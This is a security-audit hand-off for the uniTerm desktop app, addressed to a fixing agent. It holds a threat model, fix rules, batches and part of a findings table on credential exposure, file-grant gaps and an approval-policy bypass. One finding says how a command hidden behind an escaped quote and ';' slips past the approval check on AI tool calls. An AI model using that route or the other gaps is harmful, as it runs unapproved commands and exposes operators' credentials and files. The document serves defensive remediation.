# 安全审查修复交接单（2026-12-12 全仓审查）

> **用途**：本文档是 2026-12-12 全仓安全审查的**唯一修复依据**，供修复 agent 直接开发使用。
> 文档自带威胁模型、逐条修复单、二次核查结论、待 owner 决策的事实，以及每个发现的验证命令。

| 项目 | 值 |
|---|---|
| 审查日期 | 2026-12-12 |
| 审查基线 | `dec1d31270b01d6f1919b004d13cd33987e04f34`（分支 `sec/high-fixes`） |
| 范围 | 整个仓库：Go 后端（`app*.go`、`backend/**`、`cmd/**`）+ Vue/TS 前端（`frontend/src/**`）+ 构建打包（`build/**`、`scripts/**`） |
| 性质 | **只读审查，未修改任何业务代码**；本文档是交接单 |
| 模型 / 推理强度 | `deepseek-v4.1-flash` / `high`（审查与二次核查同模型） |
| 审查单元 | 115 个单元 / 782 个文件，全部审查完成（115/115） |
| 发现 | **239** 条（严重 0 · 高 24 · 中 106 · 低 109） |
| 原语（需配合其他缺陷） | 13 条 |
| 待 owner 核实的事实 | 41 条 |
| 二次核查驳回 / 非安全问题 | 42 条（不要重复上报） |

**跑过的步骤**（全部完成，无跳过）：单元审查 → 二次核查 → 跨单元 pass 第 1 轮 → 依赖检查（OSV，17 条公告全部判 `no-defect`：均为 dev/构建期依赖）→ 跨单元 pass 第 2 轮（用本地依赖源码解析 open 项）→ 生命周期 pass → 入口点 pass → 依赖解析器 → 历史透镜（15 个安全修复提交）→ 变体搜索 → 链式步骤。

**本文档相对其它产物的地位**：`FINAL-REPORT.md` 是机器生成的原始报告；本文档是它的**可执行版本**，补齐了威胁模型、修复批次、逐条验证命令与状态跟踪表。两者条目一一对应（`F-*` / `X-*` 编号相同）。

> **语言约定**：文档骨架、批次、验证命令与状态表为中文（符合 `docs/dev/` 惯例）；逐条发现的正文（标题/攻击者/路径/缺失控制/影响/修复/核查理由）保留审查时的英文原文，以**避免翻译漂移**——修复时要对照的是代码，不是译文。需要中文摘要时看 §3 总表与 §2 批次。

---

## 目录

0. [给修复 agent 的执行须知](#0-给修复-agent-的执行须知)
1. [威胁模型](#1-威胁模型)
2. [修复批次与顺序](#2-修复批次与顺序)
3. [问题总表（按等级）](#3-问题总表按等级)
4. [逐条修复单（按模块）](#4-逐条修复单按模块)
5. [原语：需配合其他缺陷](#5-原语需配合其他缺陷)
6. [待 owner 核实的事实](#6-待-owner-核实的事实)
7. [已驳回与非安全问题（勿重复上报）](#7-已驳回与非安全问题勿重复上报)
8. [审计缺口与已知限制](#8-审计缺口与已知限制)
9. [状态跟踪表](#9-状态跟踪表)
10. [附录：验证命令与数据来源](#10-附录验证命令与数据来源)

---

## 0. 给修复 agent 的执行须知

### 0.1 硬性规则

1. **先读仓库约束**：根 `AGENTS.md`（Vue 3 `<script setup>`、Element Plus、i18n 全量翻译、Pinia 直连 store 文件、Go UUID/RWMutex、严格 TS）。
2. **一次只修一条发现**，每条独立提交，提交信息 `fix(scope): description` / `feat(scope):` / `perf(scope):`。
3. **每条都要有回归测试**：Go 用表驱动测试；前端用 vitest。修不出可测边界的，在提交信息里写明原因。
4. **行号会漂移**。本文档的 `file:line` 只对基线 `dec1d31270b01d6f1919b004d13cd33987e04f34` 有效；**以函数名 / 符号名定位**，行号仅作参考。
5. **不要为了过测试而放宽约束**：不得修改 `tsconfig` 或绑定类型 shim 来消除类型错误。
6. **不要编辑生成物**：`frontend/bindings/**`（`wails3 generate bindings` 生成，gitignored）、`frontend/vendor/*.tgz`。
7. 每条修完后更新本文档 §9 状态跟踪表。

### 0.2 必须保留的既有加固（改动涉及这些路径时逐项确认没被削弱）

| 加固 | 位置 | 语义 |
|---|---|---|
| `fileGrants` / `requireFileGrant` | `file_grants.go` | 原始文件绑定只能操作操作员通过对话框或系统拖放选中的路径 |
| `rejectDotDotPath` | `file_grants.go` | 含 `..` 段的传输路径在触盘前拒绝 |
| `SafeLocalJoin` / `SafeRemoteName` | `backend/utils/path.go` | 远端名字只能是单个路径分量；拼接后的相对路径必须留在根内（两种分隔符都算） |
| known_hosts TOFU fail-closed | `backend/session/hostkey.go` `verifyHostKey` | 主机键不匹配即拒绝；存储存在但读不出时**不**降级为首用信任 |
| 跳板机主机键校验目标 | `backend/session/hostkey.go` `hostKeyVerifyTarget` | 在原始目标名下校验，绝不在被改写的 127.0.0.1 名下校验 |
| RDP 证书 pin | `backend/session/rdp_pins.go` `checkRDPCertPin` | 与存储 pin 不一致即拒绝 |
| 更新签名链 | `backend/update/signature.go`、`validate.go`、`apply.go` | `checksums.txt` 的 ed25519 分离签名 → 资产 allowlist → SHA-256 → 解包后重新哈希 |
| 渲染层 redaction | `app.go` `redactConnections`、`app_ai.go` `maskAIModelKeys` | 连接 / 身份 / 代理 / 模型密钥在进入 renderer 前打码 |
| HTML 清洗 | `frontend/src/utils/markdown.ts` `sanitizeRenderedHtml` | 模型与 Markdown 派生的 HTML 必须过清洗器才可 `v-html` |
| CSP | `app_csp.go` `buildContentSecurityPolicy` | 生产资产 `script-src 'self'` + 单个 sha256 内联引导 |
| MCP 鉴权与 Scope | `backend/ai/mcp/server.go` `authMiddleware`、`requireScope` | 无合法 bearer 先 401；token 缺能力类即拒绝 |
| server 变体方法策略 | `backend/serverpolicy/policy.go` `Allowed`、`confine.go` | 未列出的方法不绑定；客户端路径解析符号链接后仍须留在其根内 |
| fork 依赖替换 | `go.mod` `replace` | 不得随手改回上游，除非同时评估 X11/mosh 功能（见 `docs/dev/go-fork-baselines.md`） |

### 0.3 禁止事项

- 禁止用 Options API 写 Vue 组件；禁止新增未翻译的 UI 文案（11 个 locale 全量）；禁止按路径 barrel 导入 store（直接导入 store 文件）。
- 禁止引入 ESLint / Prettier。
- 禁止为了让某条发现「看起来已修」而删除测试或放宽断言。
- 禁止把 `Not wanted`（§1.5）里的条目当缺陷修：那是**已记录的设计取舍**。

### 0.4 每条发现的验证方式

§4 每条都带一行「修复后验证」，给出该文件所属包的测试命令。全量闸门见 §10。

---

## 1. 威胁模型

> 本节是审查所用的威胁模型（`THREAT-MODEL.md` 原文），说明谁是攻击者、什么算缺陷、哪些**不算**。修复时按它判断优先级；不要修 `Not wanted` 里的条目。

### System
uniTerm is a Wails v3 desktop application: a Go backend process driving a Vue 3 renderer inside the operator's own webview, used by one human operator to reach remote hosts, databases, file servers, containers, Kubernetes clusters and AI model providers (`README.md`, `AGENTS.md`).
The modeled deployment is the desktop build: the backend is a local process, `appServiceOptions()` returns empty options so every exported `App` method is bound, and the renderer is its only caller (`app_service_options_desktop.go`).
The same tree also builds a headless server variant behind `-tags server` (`app_service_options_server.go`, `backend/serverpolicy/`, `deploy/docker/`), with a default-deny method policy and per-tenant path confinement. It is in this repository and is in scope for review (S13); its exposure and tenancy are `(assumed)`.
The process holds credentials, live terminals and real infrastructure, so the renderer, every remote endpoint and every file the operator opens are treated as untrusted input (`SECURITY.md`).
Update artifacts are fetched from public release hosts and installed locally; the operator's data directory holds all stores and the credential vault (assumed).

### Principals
- P1 Remote endpoint: a host, database server, file server, container or cluster API, or release host that uniTerm dials, when malicious or compromised. Controls: everything it sends back — terminal output, banners, listings, file names and contents, query results, manifests, release metadata and asset bytes. Trusted for: nothing.
- P2 Sync backend: a Git repository or snapshot backend (WebDAV/SFTP/S3/SMB) the operator configured, when malicious or compromised. Controls: commit history, `manifest.json`, `.sync-salt`, ciphertext blobs, server responses. Trusted for: nothing.
- P3 AI model provider and model output: the configured provider endpoint and the text and tool calls it returns, when malicious, compromised or injected. Controls: tool names, tool arguments, self-reported risk, message text, upstream responses. Trusted for: nothing.
- P4 File content: any file the operator opens, imports or extracts — connection exports, archives, skill zips, SQL scripts, CSV files, kubeconfigs. Controls: every field, name and byte inside it. Trusted for: nothing.
- P5 LAN peer: any host that can reach a uniTerm local service listener. Controls: protocol requests, requested paths, credentials offered. Trusted for: nothing.
- P6 Local process: an unprivileged process, or a web page, on the operator's machine. Controls: requests to loopback listeners, files in the data directory, `uniterm://` deep links. Trusted for: nothing.
- P7 External MCP agent or MCP server: an agent holding a uniTerm MCP token, or an MCP server the operator connected. Controls: tool names, arguments, connection and session ids. Trusted for: only the capability classes its token scope names.
- P8 Remote caller of the server variant: an authenticated client of the `-tags server` build, and any unauthenticated caller that can reach it. Controls: every binding argument, header and connection parameter. Trusted for: only what the method policy grants (assumed).
- P9 Operator: the human who runs the app on their own machine. Controls: connection parameters, credentials, policies, dialogs, approvals. Trusted for: everything the app can do.

### Assets
- A1 Stored credentials: connection passwords, private keys, TOTP secrets, proxy and tunnel passwords, kubeconfigs, model API keys, MCP tokens, sync tokens. An attacker gains access to every saved host.
- A2 Local filesystem: files outside the directory the operator chose. The owner loses confidentiality or integrity of their own data.
- A3 Reachable infrastructure: remote hosts, databases, clusters and containers behind saved connections. An attacker acts with the operator's authority.
- A4 Session content: terminal screens, command output, session logs and audit records, which may carry secrets the operator typed.
- A5 Control plane: the ability to make the app run a command, move a file or open a connection.
- A6 Configuration integrity: the local stores and the sync repository, including which connections, skills and commands exist.
- A7 Installed binary and update channel: what runs on the operator's machine after an update.
- A8 Process availability: memory, disk and goroutines of the local backend.
- A9 Tenant isolation in the server variant: one client's data directory, connections and sessions reached from another client (assumed).

### Wanted
- W1 A remote-controlled name or path escaping the directory it was joined onto. Where: S2, S5, S12. Why: a hostile server chooses the name (assumed).
- W2 A command or file operation the operator never approved, remote or local. Where: S6, S7, S4, S13. Why: model output or a local process drives an execution path (assumed).
- W3 A stored secret reaching the renderer, a log, a remote endpoint or a local process. Where: S9, S11, S7. Why: one process holds every credential (assumed).
- W4 An update payload accepted without a valid signature chain. Where: S10. Why: the update replaces the binary the operator trusts (assumed).
- W5 A changed server identity accepted silently. Where: S1. Why: a network attacker then reads the whole session (assumed).
- W6 Unbounded memory, disk or row growth driven by a remote endpoint. Where: S2, S3, S10, S7. Why: the backend is a single local process (assumed).
- W7 An operator- or model-supplied identifier reaching a driver, a CLI argument or a shell unquoted. Where: S3, S4, S13. Why: names are typed by hand and by the model (assumed).
- W8 A loopback or LAN listener reached without its token, origin check or containment. Where: S7, S12. Why: any local process or LAN host can connect (assumed).
- W9 Imported configuration executing code when a connection is opened. Where: S8. Why: an import file is attacker-authored data (assumed).
- W10 A hostile sync remote overwriting or wiping local configuration. Where: S5. Why: sync writes into the stores (assumed).
- W11 In the server variant, a caller reaching a bound method, a path or a session the method policy or the path confinement denies. Where: S13. Why: the server build exposes the same bindings to a remote client (assumed).

### Not wanted
- N1 A report that the MCP read-class tools run without a per-call dialog under the default policy. Reason: accepted trade-off; a screen or output buffer may contain passwords, and mitigations are listed. Source: `SECURITY.md` "Known trade-offs".
- N2 A report that the SFTP local pane can browse the whole disk. Reason: browsing is by design; mutating and content operations require an explicitly granted directory. Source: `SECURITY.md`.
- N3 A report that plain govulncheck cannot see the forked Go modules under their upstream names. Reason: known; baselines and the upgrade procedure are tracked. Source: `SECURITY.md`, `docs/dev/go-fork-baselines.md`.
- N4 A report that shipped Windows binaries are unsigned and may trigger antivirus false positives. Reason: documented known issue; official download channels are named. Source: `README.md`.

### Validation
- V1 A finding must name the file and symbol where the control is missing or bypassed, and show the input reaching the sink without passing an existing enforcement point.
- V2 A path or name finding must show the value crossing the containment check, not merely that a traversal-shaped string is parsed.
- V3 An approval or policy finding must state the policy value in effect and show the call completing with no prompt.
- V4 An update finding must name which link fails — host allowlist, signature, checksum, or re-hash — because each link is checked separately.
- V5 A finding must not rest on a control the repository documents as deliberately absent (see Not wanted).
- V6 A server-variant finding must name the policy entry and the confinement function that should have stopped the call.

### Surfaces
#### S1 Remote session transport
- paths: `backend/session/ssh_session.go`, `backend/session/mosh_session.go`, `backend/session/telnet_session.go`, `backend/session/tcp_session.go`, `backend/session/serial_session.go`, `backend/session/hostkey.go`, `backend/session/rdp_pins.go`, `app_terminal.go`
- reached by: P1, P3, P9
- input: bytes the remote sends (terminal output, banners, OSC sequences), host/port/auth parameters the operator types, command text the agent injects into the session
- invariants:
  - I1 A pinned host presenting any other key — including a different key type — is refused and surfaced as a change event instead of being re-trusted. Enforced: `backend/session/hostkey.go` `verifyHostKey`.
  - I2 A jump-host tunnel verifies the host key under the original target, never under the rewritten loopback address. Enforced: `backend/session/hostkey.go` `hostKeyVerifyTarget`.
  - I3 A known_hosts store that exists but cannot be read or decoded refuses connections instead of degrading to first use. Enforced: `backend/session/hostkey.go` `verifyHostKey`.
  - I4 An RDP server certificate that differs from the stored pin is refused. Enforced: `backend/session/rdp_pins.go` `checkRDPCertPin`.
- sinks: session output rendered in the webview, bytes written into the remote PTY, credentials typed into the session

#### S2 File transfer and file browsing
- paths: `backend/session/sftp_session.go`, `backend/session/scp_session.go`, `backend/session/ftp_session.go`, `backend/session/smb_session.go`, `backend/session/webdav_session.go`, `backend/session/s3_session.go`, `backend/session/local_file_session.go`, `backend/session/transfer_events.go`, `app_file_transfer.go`, `file_grants.go`, `backend/utils/path.go`
- reached by: P1, P4, P9
- input: remote listings, file names, contents, sizes and symlink targets; local paths the renderer supplies
- invariants:
  - I1 A remote-supplied name is usable only as a single path component, and a joined relative path must stay inside its root on both separator styles. Enforced: `backend/utils/path.go` `SafeRemoteName`, `backend/utils/path.go` `SafeLocalJoin`.
  - I2 A raw file binding refuses a path the operator never selected through a dialog or an OS drop. Enforced: `file_grants.go` `requireFileGrant`.
  - I3 A transfer path containing a `..` segment is refused before the filesystem is touched. Enforced: `file_grants.go` `rejectDotDotPath`.
  - I4 Containment of a granted local path is re-checked after symlink and junction resolution. Enforced: `app_file_transfer.go` `resolveGrantedLocalPath`.
  - I5 A local recursive copy whose destination lies inside its source is refused. Enforced: `backend/session/sftp_session.go` `checkLocalCopyPaths`.
- sinks: writes to and reads from the operator's disk, uploads to the remote, external editor and "open with" launches

#### S3 Database connections and query execution
- paths: `backend/database/executor.go`, `backend/database/safeident.go`, `backend/database/engine.go`, `backend/database/provider.go`, `backend/session/redis_session.go`, `app_database.go`
- reached by: P1, P3, P9
- input: SQL text, database/schema/table/column identifiers, row values, CSV files, result sets and column metadata from the server
- invariants:
  - I1 An identifier embedded in generated SQL is quoted for its dialect and rejected when it contains NUL bytes, dot segments or excessive length. Enforced: `backend/database/safeident.go` `SafeMyIdent`.
  - I2 A `DEFAULT` literal is accepted only as a number, string, NULL, boolean or `CURRENT_*` form. Enforced: `backend/database/safeident.go` `SafeDefaultLiteral`.
  - I3 One ad-hoc statement is bounded by a 30 s context and a 10 000-row scan cap. Enforced: `backend/database/executor.go` `executeQueryArgs`.
  - I4 Capped Redis value reads fall back to a 1000-item batch. Enforced: `backend/session/redis_session.go` `defaultRedisReadLimit`.
- sinks: statements executed against the server, dump and CSV files written to disk, result cells rendered in the webview

#### S4 Container and Kubernetes execution
- paths: `backend/container/commands.go`, `backend/container/runner_local.go`, `backend/container/runner_ssh.go`, `backend/k8s/exec.go`, `backend/k8s/rest.go`, `app_container.go`
- reached by: P1, P9
- input: pod, namespace, container and image names, REST paths and bodies, log output, kubeconfig content, container ids
- invariants:
  - I1 The runtime binary is resolved from `PATH` or a fixed candidate list rather than taken from caller input. Enforced: `backend/container/runner_local.go` `resolveBinary`.
  - I2 A Kubernetes exec stream is opened without a TTY so output stays parseable. Enforced: `backend/k8s/exec.go` `dialExecWS`.
  - I3 A kubeconfig path is granted before it is read. Enforced: `app_container.go` `grantKubeconfigPath`.
- sinks: process execution on the local machine or over SSH, arbitrary REST calls to the cluster API, container filesystem reads and writes

#### S5 Sync
- paths: `backend/sync/crypto.go`, `backend/sync/git.go`, `backend/sync/snapshot.go`, `backend/sync/sync_service.go`, `backend/sync/webdav.go`, `backend/sync/sftp.go`, `backend/sync/s3.go`, `backend/sync/smb.go`
- reached by: P2, P9
- input: `manifest.json`, `.sync-salt`, ciphertext blobs, commit history, remote responses, server URL and secret
- invariants:
  - I1 A manifest file name outside the sync whitelist is refused before any network read or disk write. Enforced: `backend/sync/snapshot.go` `FetchAll`.
  - I2 A fetched name is joined onto the staging directory through the traversal-checked join. Enforced: `backend/sync/snapshot.go` `FetchAll`, `backend/utils/path.go` `SafeLocalJoin`.
  - I3 Blobs are AES-GCM encrypted with the file name bound as additional data, and a repo stamped with the current format version refuses the legacy unbound form. Enforced: `backend/sync/crypto.go` `decryptBytes`.
  - I4 Sync refuses to run while the credential store is locked. Enforced: `backend/sync/sync_service.go` `requireUnlocked`.
  - I5 A Git remote that would carry the token in cleartext is refused. Enforced: `backend/sync/git.go` `validateRepoURL`.
- sinks: local stores overwritten through `ImportPlain`, files written to the staging directory, the sync token sent to the remote

#### S6 AI assistant and tool-call execution
- paths: `app_ai.go`, `backend/ai/mcp/risk.go`, `frontend/src/services/agent.ts`, `frontend/src/services/terminalAgent.ts`, `frontend/src/services/llm.ts`
- reached by: P3, P4, P9
- input: model output including tool names, arguments and self-reported risk; terminal output fed back as context; skill and command bodies; base URL and key
- invariants:
  - I1 A tool call's risk is computed locally and the model's self-reported risk may only raise it. Enforced: `frontend/src/services/agent.ts` `getRisk`.
  - I2 A command observed in untrusted tool output always needs confirmation in the confirm modes. Enforced: `frontend/src/services/agent.ts` `shouldConfirm`.
  - I3 The execution policy defaults to `confirm_write` and an unknown stored value falls back to it. Enforced: `backend/store/settings_store.go` `defaultExecutionMode`.
  - I4 The renderer never receives a stored model API key in plaintext. Enforced: `app_ai.go` `maskAIModelKeys`.
  - I5 A model base URL must be https, or loopback http, unless the operator enabled insecure HTTP. Enforced: `app_ai.go` `validateLLMBaseURL`.
- sinks: commands typed into live terminals, MCP tool calls, attachment files read from disk, model output rendered as HTML

#### S7 MCP server listener
- paths: `backend/ai/mcp/server.go`, `backend/ai/mcp/tools.go`, `backend/ai/mcp/tools_job.go`, `backend/ai/mcp/risk.go`, `app_mcp.go`
- reached by: P6, P7, P9
- input: JSON-RPC bodies, tool names and arguments, `Authorization`, `Origin` and `Host` headers, connection and session ids
- invariants:
  - I1 A request without a valid bearer token is answered 401 before the host policy is evaluated. Enforced: `backend/ai/mcp/server.go` `authMiddleware`.
  - I2 While the listener is loopback-only, a non-loopback Origin or Host is refused. Enforced: `backend/ai/mcp/server.go` `guardMiddleware`.
  - I3 A tool call whose token lacks the capability class is refused. Enforced: `backend/ai/mcp/server.go` `requireScope`.
  - I4 Request bodies are capped and header reads are bounded. Enforced: `backend/ai/mcp/server.go` `guardMiddleware`.
  - I5 A panic inside a tool handler becomes a JSON-RPC error instead of killing the process. Enforced: `backend/ai/mcp/server.go` `recoverMiddleware`.
  - I6 Approval prompts are counted per client in a ten-per-minute window. Enforced: `backend/ai/mcp/server.go` `approvalRateMax`.
- sinks: command execution on saved connections, SFTP reads and writes, approval dialogs, the audit log

#### S8 Importers
- paths: `backend/importer/importer.go`, `backend/importer/sanitize.go`, `backend/importer/crypto.go`, `app.go`
- reached by: P4, P9
- input: connection exports from other terminal and database clients, their fields, group trees and passwords
- invariants:
  - I1 Imported connections lose every field that would execute without further confirmation, including post-login automation and the X11 custom command. Enforced: `backend/importer/sanitize.go` `SanitizeImported`.
- sinks: new connection records in the store, later used to dial and to run automation

#### S9 Credential and secret storage
- paths: `backend/credentials/crypto.go`, `backend/credentials/store.go`, `backend/credentials/meta.go`, `backend/store/connection_store.go`, `backend/store/skills_store.go`, `app.go`
- reached by: P6, P9
- input: master password, keychain entries, config files on disk, secret field values
- invariants:
  - I1 A field secret is stored as AES-GCM ciphertext with a fresh random nonce per value. Enforced: `backend/credentials/crypto.go` `EncryptField`.
  - I2 Encrypting while the store is locked fails instead of writing plaintext. Enforced: `backend/credentials/store.go` `Encrypt`.
  - I3 The store reports whether it holds a usable key, and callers that need secrets must find it unlocked. Enforced: `backend/credentials/store.go` `Unlocked`.
  - I4 A secret for one connection is resolved by id rather than shipped inside a listing. Enforced: `app.go` `ResolveConnectionSecret`.
- sinks: files in the data directory, OS keychain entries, payloads returned to the renderer

#### S10 Update checking and signature verification
- paths: `backend/update/checker.go`, `backend/update/validate.go`, `backend/update/signature.go`, `backend/update/download.go`, `backend/update/apply.go`
- reached by: P1, P9
- input: release metadata, `checksums.txt` and its detached signature, asset bytes, redirect targets
- invariants:
  - I1 `checksums.txt` is trusted only when its detached ed25519 signature verifies against the embedded public key; otherwise the checksum set is empty and nothing can be installed. Enforced: `backend/update/signature.go` `VerifyChecksumsSignature`, `backend/update/checker.go` `fetchChecksums`.
  - I2 An asset with a missing or malformed checksum, or a URL outside the release-host allowlist, is refused before a byte is fetched. Enforced: `backend/update/validate.go` `Validate`.
  - I3 Plaintext http is refused for any non-loopback asset host. Enforced: `backend/update/validate.go` `validateAssetURL`.
  - I4 The payload's SHA-256 must match before extraction, and the extracted binary is re-hashed before it is applied. Enforced: `backend/update/download.go` `Download`, `backend/update/apply.go` `openVerifiedBinary`.
- sinks: replacement of the installed binary, package installation with elevation

#### S11 Local renderer and IPC boundary
- paths: `app.go`, `app_csp.go`, `app_terminal.go`, `frontend/src/utils/markdown.ts`, `frontend/src/components/AIMessage.vue`
- reached by: P1, P3, P4, P9
- input: terminal output, AI messages, update notes, file names, database cells — everything the renderer displays; every binding argument the renderer sends
- invariants:
  - I1 Production assets carry a CSP whose script-src is `'self'` plus one sha256-hashed inline bootstrap. Enforced: `app_csp.go` `buildContentSecurityPolicy`.
  - I2 HTML derived from model or markdown content passes the sanitizer before it is bound to `v-html`. Enforced: `frontend/src/utils/markdown.ts` `sanitizeRenderedHtml`.
  - I3 Connection secrets are blanked and replaced by presence flags before a listing crosses into the renderer. Enforced: `app.go` `redactConnections`.
  - I4 A raw file read from the renderer is size-checked after a stat and before the allocation. Enforced: `app_terminal.go` `ReadFileBase64`.
- sinks: script execution in the webview, binding calls that touch the filesystem, the network and the credential vault

#### S12 Local listeners: loopback proxies and LAN services
- paths: `backend/session/vnc_proxy.go`, `backend/session/spice_proxy.go`, `backend/session/ws_proxy_server.go`, `backend/localsrv/http.go`, `backend/localsrv/safepath.go`, `backend/localsrv/bindhost.go`
- reached by: P5, P6, P9
- input: WebSocket upgrade requests and their query tokens, HTTP/FTP/S3/TFTP requests from LAN peers, requested paths
- invariants:
  - I1 A loopback remote-desktop proxy refuses a request whose per-listen random token does not match. Enforced: `backend/session/vnc_proxy.go` `Start`.
  - I2 A loopback proxy accepts one WebSocket pair at a time. Enforced: `backend/session/vnc_proxy.go` `Start`.
  - I3 Loopback proxy listeners bound the header read. Enforced: `backend/session/ws_proxy_server.go` `newWSProxyServer`.
  - I4 A served path is contained in its root both lexically and after symlink resolution. Enforced: `backend/localsrv/safepath.go` `resolveWithinRoot`.
- sinks: files served from or written to the operator's disk, the remote desktop session stream

#### S13 Server variant: method policy and tenant confinement
- paths: `app_service_options_server.go`, `backend/serverpolicy/policy.go`, `backend/serverpolicy/methods.go`, `backend/serverpolicy/confine.go`, `backend/serverpolicy/container.go`, `deploy/docker/docker-compose.yml`
- reached by: P8, P9
- input: every binding argument, path, connection id and session id a remote client sends; the deployment's client authentication and tenancy configuration (assumed)
- invariants:
  - I1 A method that the policy does not list is refused rather than bound. Enforced: `backend/serverpolicy/policy.go` `Allowed`.
  - I2 A client-supplied path is confined to that client's root after symlink resolution. Enforced: `backend/serverpolicy/confine.go`.
- sinks: every bound `App` method reachable over the network, the data directory of each tenant, the credentials of each tenant (assumed)

### Global invariants
- G1 Every secret field is blanked before a connection, identity or proxy listing is returned to the renderer. Enforced: `app.go` `redactConnections`.
- G2 No raw file binding touches a path the operator did not select through a dialog or an OS drop. Enforced: `file_grants.go` `requireFileGrant`.
- G3 SSH host keys are verified fail-closed against a persistent known_hosts store. Enforced: `backend/session/hostkey.go` `verifyHostKey`.
- G4 Update assets come only from an allow-listed release host and only with a verified checksum. Enforced: `backend/update/validate.go` `validateAssetURL`.
- G5 Every request to the MCP endpoint carries a valid bearer token. Enforced: `backend/ai/mcp/server.go` `authMiddleware`.
- G6 Production webview assets are served under a CSP with no inline script beyond one hashed bootstrap. Enforced: `app_csp.go` `cspMiddleware`.
- G7 In the server variant, no bound method is reachable by a client that the policy does not list for it. Enforced: `backend/serverpolicy/policy.go` `Allowed`.

<!-- Drafting agent's note: the surfaces above were read; backend/localsrv/http.go, backend/importer/crypto.go, backend/webproxy/, backend/recorder/, backend/packetcap/, backend/netscan/, backend/firewall/, backend/session/local_session_windows.go, backend/session/local_admin_windows.go and backend/ai/mcpclient/ were not read in the drafting pass, so no invariants are stated for them. -->

---

## 2. 修复批次与顺序

按「一个 agent 一个目录」切批，避免同文件冲突。每批内部先修高等级。

| 批次 | 模块 | 发现数 | 高 | 中 | 低 | 说明 |
|---|---|---|---|---|---|---|
| 1 | backend/session | 43 | 1 | 23 | 19 | **优先**：含高等级发现 |
| 2 | frontend/components | 27 | 1 | 14 | 12 |  |
| 3 | app 绑定层（app*.go） | 21 | 7 | 10 | 4 | **优先**：含高等级发现 |
| 4 | frontend/services | 18 | 2 | 6 | 10 |  |
| 5 | backend/ai | 15 | 4 | 2 | 9 | **优先**：含高等级发现 |
| 6 | cmd/uniterm-gateway | 15 | 3 | 10 | 2 | **优先**：含高等级发现 |
| 7 | backend/localsrv | 12 | 0 | 7 | 5 |  |
| 8 | backend/importer | 9 | 2 | 4 | 3 |  |
| 9 | backend/database | 9 | 0 | 5 | 4 |  |
| 10 | backend/sync | 8 | 1 | 4 | 3 | **优先**：含高等级发现 |
| 11 | build/（打包与平台工程） | 7 | 1 | 2 | 4 |  |
| 12 | frontend/composables | 7 | 0 | 0 | 7 |  |
| 13 | backend/packetcap | 6 | 0 | 4 | 2 |  |
| 14 | backend/store | 6 | 0 | 3 | 3 |  |
| 15 | backend/webproxy | 4 | 1 | 2 | 1 | **优先**：含高等级发现 |
| 16 | 仓库根（其他） | 4 | 1 | 2 | 1 |  |
| 17 | frontend/utils | 4 | 0 | 0 | 4 |  |
| 18 | backend/k8s | 3 | 0 | 2 | 1 |  |
| 19 | backend/update | 3 | 0 | 2 | 1 |  |
| 20 | backend/container | 3 | 0 | 0 | 3 |  |
| 21 | backend/recorder | 3 | 0 | 0 | 3 |  |
| 22 | frontend/stores | 3 | 0 | 0 | 3 |  |
| 23 | backend/firewall | 2 | 0 | 2 | 0 | **优先**：含高等级发现 |
| 24 | backend/platform | 2 | 0 | 1 | 1 |  |
| 25 | backend/credentials | 2 | 0 | 0 | 2 |  |
| 26 | backend/netscan | 2 | 0 | 0 | 2 |  |
| 27 | frontend/App.vue | 1 | 0 | 1 | 0 |  |

### 2.1 建议的落地顺序

1. **先修「同一根因、跨文件多处」的族**（一次改完，避免遗漏变体）：

- **命令风险分级 / 审批绕过**（28 条）→ `backend/ai/mcp/risk.go` + `frontend/src/services/agent.ts`（两份实现**必须同步修改**，否则前端仍可绕过）
- **文件授权（fileGrants）/ 路径约束绕过**（13 条）→ `app_file_transfer.go`、`app_terminal.go`、`app_database.go`、`file_grants.go`（统一走 `requireFileGrant` / `requireSftpLocalPath`）
- **密钥打码（redaction）/ 明文存储**（37 条）→ `app.go` `redactConnections`、`app_ai.go` `maskAIModelKeys`、`backend/credentials/**`、`backend/store/**`
- **无界读取 / 无超时 / 资源耗尽**（103 条）→ `backend/session/**`、`backend/sync/**`、`app_*.go`（统一加 `io.LimitReader` + 超时上下文）
- **认证 / 会话 / 撤销 / 租户隔离**（26 条）→ `cmd/uniterm-gateway/**`、`backend/serverpolicy/**`、`server_web_extension.go`、`backend/ai/mcp/server.go`
- **注入（SQL / 命令 / SSRF / CSV / 终端）**（13 条）→ `backend/database/**`、`backend/firewall/**`、`app_database.go`、`app_ai.go`
- **密码学 / TLS / 证书 / 不安全默认**（11 条）→ `backend/update/**`、`backend/session/*pins*`、`backend/credentials/crypto.go`、`app_csp.go`
- **其余单点问题**（8 条）→ 见 §4 逐模块清单。

2. 再按 §2 表格逐模块收尾（含单点问题）。
3. 每批结束时跑 §10 的全量闸门；`go test ./...`、`npx vitest run`、`npm run typecheck` 必须全绿再提交。
4. 全部修完后跑一次 `govulncheck ./...` 与 `npm audit --omit=dev` 确认没有引入新依赖问题。

---

## 3. 问题总表（按等级）

等级说明：**高** = 直接导致凭据/代码执行/跨租户越权；**中** = 需前置条件或影响有限；**低** = 纵深防御、可用性、信息量有限的泄露。

### 高（24 条）

| ID | 类别 | 位置 | 一句话 | 核查 |
|---|---|---|---|---|
| [F-a855a55dde](#f-a855a55dde) | credential-exfiltration | `app_ai.go:230` | Stored model API key is sent to a base URL chosen by the caller, not to the stored model's endpoint | 已确认 |
| [X-e4389d07cb](#x-e4389d07cb) | sensitive-data-exposure | `app_ai.go:3146` | Android frame bridge calls ListMCPClients, which hands the vault-decrypted external-MCP bearer tokens and env keys to the page | 已确认 |
| [X-39e51c9820](#x-39e51c9820) | missing-path-authorization | `app_database.go:310` | Android frame bridge reaches DBPreviewCSV and DumpTableToFile, which skip the file grant, so a hostile page reads, creates and truncates any local file | 已确认 |
| [X-4aac9dd624](#x-4aac9dd624) | missing-file-grant | `app_file_transfer.go:75` | SftpRetryTransfer re-runs a renderer-supplied transfer spec with no local grant or traversal check | 已确认 |
| [F-7410870c7c](#f-7410870c7c) | missing-path-authorization | `app_file_transfer.go:417` | SftpGet and SftpPut touch any local path without the local-pane grant check | 已确认 |
| [X-da7acba88d](#x-da7acba88d) | missing-path-authorization | `app_file_transfer.go:511` | A renderer-created local-file session turns the remote-path file bindings (SftpGetContent, SftpPutContent, SftpRemove, SftpRename, SftpChmod, SftpMakeDir, SftpC | 已确认 |
| [X-0ae4928d1a](#x-0ae4928d1a) | secret-disclosure-to-renderer | `app.go:2539` | Sync reload broadcasts store:settings:changed and store:ai:changed with plaintext model API keys to the renderer | 已确认 |
| [X-98db05c1d6](#x-98db05c1d6) | approval-policy-bypass | `backend/ai/mcp/risk.go:95` | Backend risk splitter treats a backslash-escaped quote as a quoted span, so a command behind `;` grades read and runs with no approval dialog | 已确认 |
